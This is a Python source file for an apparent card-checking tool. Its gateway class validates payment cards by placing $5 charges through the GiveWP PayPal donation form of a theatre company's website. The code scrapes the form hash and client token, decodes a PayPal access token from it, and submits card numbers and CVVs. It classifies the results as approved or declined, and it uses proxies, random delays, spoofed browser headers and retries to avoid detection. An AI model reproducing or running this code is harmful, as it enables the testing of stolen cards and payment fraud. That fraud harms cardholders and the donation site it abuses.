"""
PayPal CVV 5$ Gateway using atlanticcitytheatrecompany.com
Charges $5 via GiveWP PayPal Commerce integration
"""

import requests
import re
import json
import base64
import os
import asyncio
import time
import random
from typing import Dict, Any
from .base import BaseGateway
from .utils import validate_card_format, get_card_info

# HTTP Proxy configuration
HTTP_PROXY_URL = os.getenv('HTTP_PROXY_URL', '')

PROXY_CONFIG = {
    'http': HTTP_PROXY_URL,
    'https': HTTP_PROXY_URL
} if HTTP_PROXY_URL else {}


class PayPalCVV5Gateway(BaseGateway):
    """
    PayPal CVV 5$ Gateway using atlanticcitytheatrecompany.com
    Verifies CVV by charging $5 via PayPal Commerce
    """

    @property
    def name(self) -> str:
        return "PayPal CVV 5$"

    @property
    def code(self) -> str:
        return "paypal_cvv_5"

    @property
    def description(self) -> str:
        return "PayPal $5 CVV verification via atlanticcitytheatrecompany.com"

    def __init__(self):
        self.base_url = "https://atlanticcitytheatrecompany.com"
        self.donate_url = f"{self.base_url}/donations/donate/"
        self.form_id = "455"

    def _parse_paypal_error(self, data: Dict[str, Any], amount: str = "5") -> str:
        """Parse PayPal error response and extract meaningful message"""
        if data.get("success"):
            return f"Charged - ${amount} ✅"

        text = str(data)
        status = ""

        # Try different error patterns
        if "'data': {'error': ' " in text:
            status = text.split("'data': {'error': ' ")[1].split('.')[0]
        elif "'details': [{'issue': '" in text:
            status = text.split("'details': [{'issue': '")[1].split("'")[0]
        elif "issuer is not certified. " in text:
            status = text.split("issuer is not certified. ")[1].split('.')[0]
        elif "system is unavailable.  " in text:
            status = text.split("system is unavailable. ")[1].split('.')[0]
        elif "C does not match. " in text:
            status = text.split("not match. ")[1].split('.')[0]
        elif "service is not supported. " in text:
            status = text.split("service is not supported. ")[1].split('.')[0]
        elif "'data': {'error': '" in text:
            status = text.split("'data': {'error': '")[1].split('.')[0]
        elif "NOT_AUTHORIZED" in text:
            status = "CVV Check Failed"
        elif "UNPROCESSABLE_ENTITY" in text:
            status = "Card Declined"
        elif "'message': '" in text:
            try:
                status = text.split("'message': '")[1].split("'")[0]
            except:
                status = "Payment Failed"
        else:
            status = "Payment Failed"

        # Clean up status
        sta = status.replace(' ', '').replace('_', ' ').title()
        return sta if sta else "Payment Failed"

    async def check_card(
        self,
        card_number: str,
        exp_month: str,
        exp_year: str,
        cvv: str,
        user_id: int,
        turbo_mode: bool = False,
        retry_count: int = 0,
        max_retries: int = 3
    ) -> Dict[str, Any]:
        """
        Check card using PayPal CVV 5$ flow
        """
        print("\n" + "=" * 60)
        print("🚀 PAYPAL CVV 5$ GATEWAY (ATLANTICCITYTHEATRECOMPANY.COM)")
        print("=" * 60)

        is_valid, validation_message = validate_card_format(card_number, exp_month, exp_year, cvv)

        if not is_valid:
            print(f"❌ VALIDATION FAILED: {validation_message}")
            card_info = get_card_info(card_number)

            status = "Dead" if validation_message == "Card expired" else "Validation Failed"
            response_msg = "Card expired ❌" if validation_message == "Card expired" else validation_message

            return {
                'status': status,
                'response': response_msg,
                'bin_info': card_info,
                'card_number': card_number,
                'gateway': 'paypal_cvv_5',
                'user_id': user_id
            }

        card_info = get_card_info(card_number)
        print(f"🌍 Card Country: {card_info.get('country', 'Unknown')}")
        print(f"💳 Card Brand: {card_info.get('brand', 'Unknown')}")

        try:
            # Format expiry date for PayPal (YYYY-MM format)
            if len(exp_year) == 2:
                exp_year_full = f"20{exp_year}"
            else:
                exp_year_full = exp_year

            # Step 1: Get donation page and extract tokens
            print("\n[Step 1] Getting donation page...")
            print("=" * 60)

            # Create session for persistent cookies
            session = requests.Session()
            session.verify = False
            if PROXY_CONFIG:
                session.proxies.update(PROXY_CONFIG)

            headers_step1 = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1',
                'Sec-Fetch-Dest': 'document',
                'Sec-Fetch-Mode': 'navigate',
                'Sec-Fetch-Site': 'none',
                'Cache-Control': 'max-age=0'
            }

            # Random delay before request
            await asyncio.sleep(random.uniform(0.5, 1.5))

            response_step1 = await asyncio.to_thread(
                session.get,
                self.donate_url,
                headers=headers_step1,
                timeout=30
            )

            print(f"Status Code: {response_step1.status_code}")

            if response_step1.status_code != 200:
                raise Exception(f"Failed to get donation page: {response_step1.status_code}")

            html = response_step1.text

            # Extract form hash
            hash_match = re.search(r'name="give-form-hash"\s+value="([^"]+)"', html)
            if not hash_match:
                raise Exception("Form hash not found")
            form_hash = hash_match.group(1)
            print(f"✅ Form Hash: {form_hash}")

            # Extract client token
            token_match = re.search(r'"data-client-token":"([^"]+)"', html)
            if not token_match:
                raise Exception("Client token not found")
            token = token_match.group(1)
            print(f"✅ Client Token: {token[:30]}...")

            # Decode client token to get access token
            try:
                decoded_token = base64.b64decode(token).decode('utf-8')
                token_data = json.loads(decoded_token)

                # Extract access token from paypal.accessToken (GiveWP structure)
                paypal_data = token_data.get('paypal', {})
                access_token = paypal_data.get('accessToken')

                if not access_token:
                    raise Exception(f"Access token not found. Token structure: {list(token_data.keys())}")

                print(f"✅ Access Token: {access_token[:30]}...")
            except json.JSONDecodeError as e:
                raise Exception(f"Failed to decode JSON: {str(e)}")
            except Exception as e:
                raise Exception(f"Failed to extract access token: {str(e)}")

            # Step 2: Create PayPal order
            print("\n[Step 2] Creating PayPal order...")
            print("=" * 60)

            # Small delay
            await asyncio.sleep(random.uniform(0.3, 0.8))

            headers_step2 = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
                'Accept': '*/*',
                'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                'Content-Type': 'multipart/form-data; boundary=----WebKitFormBoundaryAN1KERz9c8Vz8xoK',
                'Origin': self.base_url,
                'Referer': self.donate_url,
                'Sec-Ch-Ua': '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
                'Sec-Ch-Ua-Mobile': '?0',
                'Sec-Ch-Ua-Platform': '"Windows"',
                'Sec-Fetch-Dest': 'empty',
                'Sec-Fetch-Mode': 'cors',
                'Sec-Fetch-Site': 'same-origin'
            }

            # Build multipart form data
            boundary = '----WebKitFormBoundaryAN1KERz9c8Vz8xoK'
            form_parts = []

            fields = {
                'give-form-id-prefix': '455-1',
                'give-form-id': '455',
                'give-current-url': self.donate_url,
                'give-form-url': self.donate_url,
                'give-form-minimum': '5.00',
                'give-form-maximum': '999999.99',
                'give-form-hash': form_hash,
                'give-price-id': 'custom',
                'give-amount': '5.00',
                'payment-mode': 'paypal-commerce',
                'give_first': 'fathi',
                'give_last': 'azzam',
                'give_email': 'fathi.wbs@gmail.com',
                'billing_country': 'US',
                'card_address': '47 W 13th St',
                'card_city': 'New York',
                'card_state': 'NY',
                'card_zip': '90001',
                'give_agree_to_terms': '1'
            }

            for name, value in fields.items():
                form_parts.append(f'--{boundary}\r\n')
                form_parts.append(f'Content-Disposition: form-data; name="{name}"\r\n\r\n')
                form_parts.append(f'{value}\r\n')

            form_parts.append(f'--{boundary}--\r\n')
            form_data = ''.join(form_parts)

            response_step2 = await asyncio.to_thread(
                session.post,
                f"{self.base_url}/wp-admin/admin-ajax.php?action=give_paypal_commerce_create_order",
                data=form_data,
                headers=headers_step2,
                timeout=30
            )

            print(f"Status Code: {response_step2.status_code}")

            if response_step2.status_code != 200:
                raise Exception(f"Failed to create order: {response_step2.status_code}")

            try:
                order_data = response_step2.json()

                # Extract order ID from nested data structure
                # Response format: {"success":true,"data":{"id":"..."}}
                if 'data' in order_data and 'id' in order_data['data']:
                    order_id = order_data['data']['id']
                else:
                    order_id = order_data.get('id')

                if not order_id:
                    raise Exception(f"Order ID not found. Response: {response_step2.text[:200]}")

                print(f"✅ Order ID: {order_id}")
            except json.JSONDecodeError:
                raise Exception(f"Invalid JSON response: {response_step2.text[:200]}")

            # Step 3: Confirm payment with card details
            print("\n[Step 3] Confirming payment with card...")
            print("=" * 60)
            print(f"Card: ****{card_number[-4:]}")
            print(f"Expiry: {exp_month}/{exp_year_full}")
            print(f"CVV: {'*' * len(cvv)}")

            # Small delay
            await asyncio.sleep(random.uniform(0.5, 1.2))

            headers_step3 = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
                'Accept': '*/*',
                'Authorization': f'Bearer {access_token}',
                'Content-Type': 'application/json'
            }

            payment_payload = {
                "payment_source": {
                    "card": {
                        "number": card_number,
                        "expiry": f"{exp_year_full}-{exp_month.zfill(2)}",
                        "security_code": cvv,
                        "attributes": {
                            "verification": {
                                "method": "SCA_WHEN_REQUIRED"
                            }
                        }
                    }
                },
                "application_context": {
                    "vault": False
                }
            }

            response_step3 = await asyncio.to_thread(
                requests.post,
                f"https://cors.api.paypal.com/v2/checkout/orders/{order_id}/confirm-payment-source",
                json=payment_payload,
                headers=headers_step3,
                proxies=PROXY_CONFIG,
                timeout=30,
                verify=False
            )

            print(f"Status Code: {response_step3.status_code}")

            try:
                payment_response = response_step3.json()
                payment_status = payment_response.get('status', '')
                print(f"💳 PayPal Status: {payment_status}")

                # Check keycheck logic
                response_text = response_step3.text

                if "NOT_AUTHORIZED" in response_text:
                    result_status = "Declined"
                    result_message = "Not Authorized - CVV Failed ❌"
                    print(f"❌ Card Declined: NOT_AUTHORIZED")
                elif "APPROVED" in response_text or payment_status == "APPROVED":
                    result_status = "Approved"
                    result_message = "CVV Match - Payment Approved ✅"
                    print(f"✅ Payment Approved!")
                else:
                    # Default to declined for any other response
                    result_status = "Declined"
                    result_message = f"Payment Failed: {payment_status} ❌"
                    print(f"❌ Payment Status: {payment_status}")

                # Step 4: Approve order (final step)
                print("\n[Step 4] Approving order...")
                print("=" * 60)

                await asyncio.sleep(random.uniform(0.3, 0.8))

                headers_step4 = {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
                    'Accept': '*/*',
                    'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                    'Content-Type': 'multipart/form-data; boundary=----WebKitFormBoundaryAN1KERz9c8Vz8xoK',
                    'Origin': self.base_url,
                    'Referer': self.donate_url,
                    'Sec-Ch-Ua': '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
                    'Sec-Ch-Ua-Mobile': '?0',
                    'Sec-Ch-Ua-Platform': '"Windows"',
                    'Sec-Fetch-Dest': 'empty',
                    'Sec-Fetch-Mode': 'cors',
                    'Sec-Fetch-Site': 'same-origin'
                }

                # Build final form data
                final_fields = {
                    'give-form-id-prefix': '455-1',
                    'give-form-id': '455',
                    'give-current-url': self.donate_url,
                    'give-form-url': self.donate_url,
                    'give-form-minimum': '5.00',
                    'give-form-maximum': '999999.99',
                    'give-form-hash': form_hash,
                    'give-price-id': 'custom',
                    'give-amount': '5.00',
                    'payment-mode': 'paypal-commerce',
                    'give_first': 'fathi',
                    'give_last': 'azzam',
                    'give_email': 'fathi.wbs@gmail.com',
                    'billing_country': 'US',
                    'card_address': '47 W 13th St',
                    'card_city': 'New York',
                    'card_state': 'NY',
                    'card_zip': '90001',
                    'give_agree_to_terms': '1',
                    'give-gateway': 'paypal-commerce'
                }

                final_parts = []
                for name, value in final_fields.items():
                    final_parts.append(f'--{boundary}\r\n')
                    final_parts.append(f'Content-Disposition: form-data; name="{name}"\r\n\r\n')
                    final_parts.append(f'{value}\r\n')

                final_parts.append(f'--{boundary}--\r\n')
                final_form_data = ''.join(final_parts)

                response_step4 = await asyncio.to_thread(
                    session.post,
                    f"{self.base_url}/wp-admin/admin-ajax.php?action=give_paypal_commerce_approve_order&order={order_id}",
                    data=final_form_data,
                    headers=headers_step4,
                    timeout=30
                )

                print(f"Final Status Code: {response_step4.status_code}")

                # 🔍 Verify Step 4 response
                try:
                    step4_response = response_step4.json()
                    print(f"📋 Step 4 JSON Response: {step4_response}")

                    # Check if the final approval was successful
                    if step4_response.get('success') == True:
                        print(f"✅ Step 4 Confirmed: Order approved successfully")
                    elif step4_response.get('success') == False:
                        # Override to Declined if Step 4 failed
                        error_data = step4_response.get('data', {})

                        # Extract detailed error message
                        if isinstance(error_data, dict) and 'error' in error_data:
                            error_obj = error_data['error']
                            error_name = error_obj.get('name', 'Unknown')
                            error_message = error_obj.get('message', 'Unknown error')

                            # Check for ORDER_NOT_APPROVED specifically
                            details = error_obj.get('details', [])
                            if details and isinstance(details, list):
                                issue = details[0].get('issue', '')
                                if issue == 'ORDER_NOT_APPROVED':
                                    error_message = f"{error_name}: Order was not approved by PayPal"
                        else:
                            error_message = str(error_data)

                        print(f"❌ Step 4 Failed: {error_message}")
                        result_status = "Declined"
                        result_message = f"PayPal declined: {error_message} ❌"
                    else:
                        # Unknown response format
                        print(f"⚠️ Step 4 Warning: Unexpected response format")
                        print(f"Response: {step4_response}")
                except json.JSONDecodeError:
                    # Non-JSON response - check text content
                    print(f"⚠️ Step 4 Non-JSON Response")
                    print(f"Response Text: {response_step4.text[:500]}")
                    if result_status == "Approved" and response_step4.status_code == 200:
                        print(f"✅ Step 4 HTTP 200 - Keeping Approved status from Step 3")

                print("=" * 60)
                print(f"✅ Final Result: {result_status} - {result_message}")
                print("=" * 60)

                return {
                    'status': result_status,
                    'response': result_message,
                    'bin_info': card_info,
                    'card_number': card_number,
                    'gateway': 'paypal_cvv_5',
                    'user_id': user_id
                }

            except json.JSONDecodeError:
                # Non-JSON response
                raise Exception(f"Invalid PayPal response: {response_step3.text[:200]}")

        except Exception as e:
            error_msg = str(e)
            print(f"❌ PayPal CVV 5$ Error: {error_msg}")

            # Retry logic
            if retry_count < max_retries:
                print(f"🔄 Retrying... (Attempt {retry_count + 1}/{max_retries})")
                await asyncio.sleep(2)
                return await self.check_card(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count + 1, max_retries
                )

            return {
                'status': 'Error',
                'response': f'Gateway Error: {error_msg}',
                'bin_info': card_info,
                'card_number': card_number,
                'gateway': 'paypal_cvv_5',
                'user_id': user_id
            }
